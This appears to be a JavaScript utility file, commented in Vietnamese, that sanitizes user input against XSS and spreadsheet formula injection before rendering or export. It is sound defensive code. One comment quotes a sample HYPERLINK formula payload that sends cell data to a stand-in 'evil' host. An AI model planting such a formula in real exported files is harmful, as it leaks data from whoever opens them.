// Cac ham loc du lieu do nguoi dung nhap truoc khi hien thi / xuat file.
// Muc dich: chan XSS va Excel Formula Injection ngay ca khi attacker
// bypass frontend goi thang Supabase REST.

// ---------- 1) SANITIZE HTML (chong XSS khi render lich_su_sua) ----------
// Chi cho phep mot so tag/attr rat han che ma EditModal thuc su sinh ra.
// Dung DOMParser (co san trong trinh duyet) de walk cay DOM thay vi regex.

const ALLOWED_TAGS  = new Set(['DIV', 'SPAN', 'B', 'I', 'BR']);
const ALLOWED_ATTRS = { DIV: ['class'], SPAN: ['class'], I: ['class'] };
// Chi cho phep ky tu an toan trong class name (tailwind + fontawesome)
const SAFE_CLASS_RE = /^[a-zA-Z0-9 _\-:/[\]]*$/;

function sanitizeNode(node, ownerDoc) {
  if (node.nodeType === Node.TEXT_NODE) {
    return ownerDoc.createTextNode(node.data);
  }
  if (node.nodeType !== Node.ELEMENT_NODE) {
    return ownerDoc.createDocumentFragment();
  }
  const tag = node.tagName;
  // Tag khong duoc phep -> bo tag, chi giu content text ben trong (thu de quy)
  if (!ALLOWED_TAGS.has(tag)) {
    const frag = ownerDoc.createDocumentFragment();
    node.childNodes.forEach(c => frag.appendChild(sanitizeNode(c, ownerDoc)));
    return frag;
  }
  const clone = ownerDoc.createElement(tag.toLowerCase());
  for (const attr of ALLOWED_ATTRS[tag] || []) {
    const v = node.getAttribute(attr);
    if (v != null && SAFE_CLASS_RE.test(v)) clone.setAttribute(attr, v);
  }
  node.childNodes.forEach(c => clone.appendChild(sanitizeNode(c, ownerDoc)));
  return clone;
}

export function sanitizeHtml(html) {
  if (html == null || html === '') return '';
  if (typeof window === 'undefined' || typeof DOMParser === 'undefined') {
    // Non-browser env: strip toan bo tag cho an toan
    return String(html).replace(/<[^>]*>/g, '');
  }
  const doc = new DOMParser().parseFromString(
    `<div id="__root">${html}</div>`, 'text/html'
  );
  const root = doc.getElementById('__root');
  const out  = document.createElement('div');
  root.childNodes.forEach(c => out.appendChild(sanitizeNode(c, document)));
  return out.innerHTML;
}

// ---------- 2) SANITIZE EXCEL CELL (chong Formula Injection) ----------
// Excel/LibreOffice/Google Sheets eval bat ky cell nao bat dau bang:
//   =  +  -  @  \t  \r
// Attacker chen =HYPERLINK("http://evil?x="&A1,"click") -> exfil du lieu
// khi nguoi khac mo file. Fix: prefix ky tu ' de Excel treat as text.
const DANGEROUS_PREFIX_RE = /^[=+\-@\t\r]/;

export function sanitizeExcelCell(v) {
  if (v === null || v === undefined) return '';
  // Giu nguyen kieu so, boolean, Date -> chung khong phai formula injection surface
  if (typeof v === 'number' || typeof v === 'boolean' || v instanceof Date) return v;
  const s = String(v);
  return DANGEROUS_PREFIX_RE.test(s) ? "'" + s : s;
}

// Tien ich xuat 1 mang thanh row Excel voi tat ca string cell da sanitize
export function sanitizeExcelRow(row) {
  return row.map(sanitizeExcelCell);
}
